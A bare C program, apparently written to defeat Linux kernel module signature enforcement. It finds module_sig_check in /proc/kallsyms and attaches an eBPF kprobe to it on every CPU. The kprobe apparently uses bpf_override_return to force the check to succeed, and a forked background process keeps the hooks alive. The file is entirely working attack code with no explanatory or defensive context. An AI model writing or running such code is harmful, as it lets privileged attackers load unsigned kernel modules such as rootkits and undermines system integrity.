#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <linux/bpf.h>
#include <linux/perf_event.h>
#include <sys/syscall.h>

static int sys_bpf(int cmd, union bpf_attr *a){ return syscall(__NR_bpf, cmd, a, sizeof(*a)); }
static int perf_open(struct perf_event_attr *pe, pid_t pid, int cpu){
    return syscall(__NR_perf_event_open, pe, pid, cpu, -1, 0);
}

int main(void){
    unsigned long addr=0;
    FILE *k=fopen("/proc/kallsyms","r");
    if(!k){ perror("kallsyms"); return 1; }
    char line[256], nm[128], ty;
    unsigned long a;
    while(fgets(line,sizeof line,k)){
        if(sscanf(line,"%lx %c %127s",&a,&ty,nm)==3 && strcmp(nm,"module_sig_check")==0){
            addr=a; break;
        }
    }
    fclose(k);
    if(!addr){ fprintf(stderr,"no sym\n"); return 1; }

    int ktype=0;
    FILE *t=fopen("/sys/bus/event_source/devices/kprobe/type","r");
    if(!t){ perror("ktype"); return 1; }
    if(fscanf(t,"%d",&ktype)!=1){ fprintf(stderr,"bad type\n"); return 1; }
    fclose(t);

    struct bpf_insn insns[] = {
        { .code=0xb7, .dst_reg=2, .src_reg=0, .off=0, .imm=0 },
        { .code=0x85, .dst_reg=0, .src_reg=0, .off=0, .imm=58 },
        { .code=0xb7, .dst_reg=0, .src_reg=0, .off=0, .imm=0 },
        { .code=0x95, .dst_reg=0, .src_reg=0, .off=0, .imm=0 },
    };
    static char log[65536];
    union bpf_attr at; memset(&at,0,sizeof(at));
    at.prog_type=BPF_PROG_TYPE_KPROBE; at.insn_cnt=4; at.insns=(unsigned long)insns;
    at.license=(unsigned long)"GPL"; at.log_buf=(unsigned long)log; at.log_size=sizeof(log); at.log_level=1;
    int pfd=sys_bpf(BPF_PROG_LOAD,&at);
    if(pfd<0){ fprintf(stderr,"prog load: %s\n%s\n",strerror(errno),log); return 1; }

    int ncpu=sysconf(_SC_NPROCESSORS_CONF), ok=0;
    for(int c=0;c<ncpu;c++){
        struct perf_event_attr pe; memset(&pe,0,sizeof(pe));
        pe.type=ktype; pe.size=sizeof(pe); pe.config=0; pe.config1=addr; pe.config2=0;
        pe.sample_period=1; pe.wakeup_events=1;
        int efd=perf_open(&pe,-1,c);
        if(efd<0){ if(c==0) fprintf(stderr,"perf: %s\n",strerror(errno)); continue; }
        if(ioctl(efd,PERF_EVENT_IOC_SET_BPF,pfd)<0){ if(c==0) fprintf(stderr,"setbpf: %s\n",strerror(errno)); close(efd); continue; }
        ioctl(efd,PERF_EVENT_IOC_ENABLE,0); ok++;
    }
    fprintf(stderr,"attached %d/%d addr=%lx\n",ok,ncpu,addr);
    if(ok==0) return 1;
    if(fork()==0){ setsid(); for(;;) pause(); }
    return 0;
}
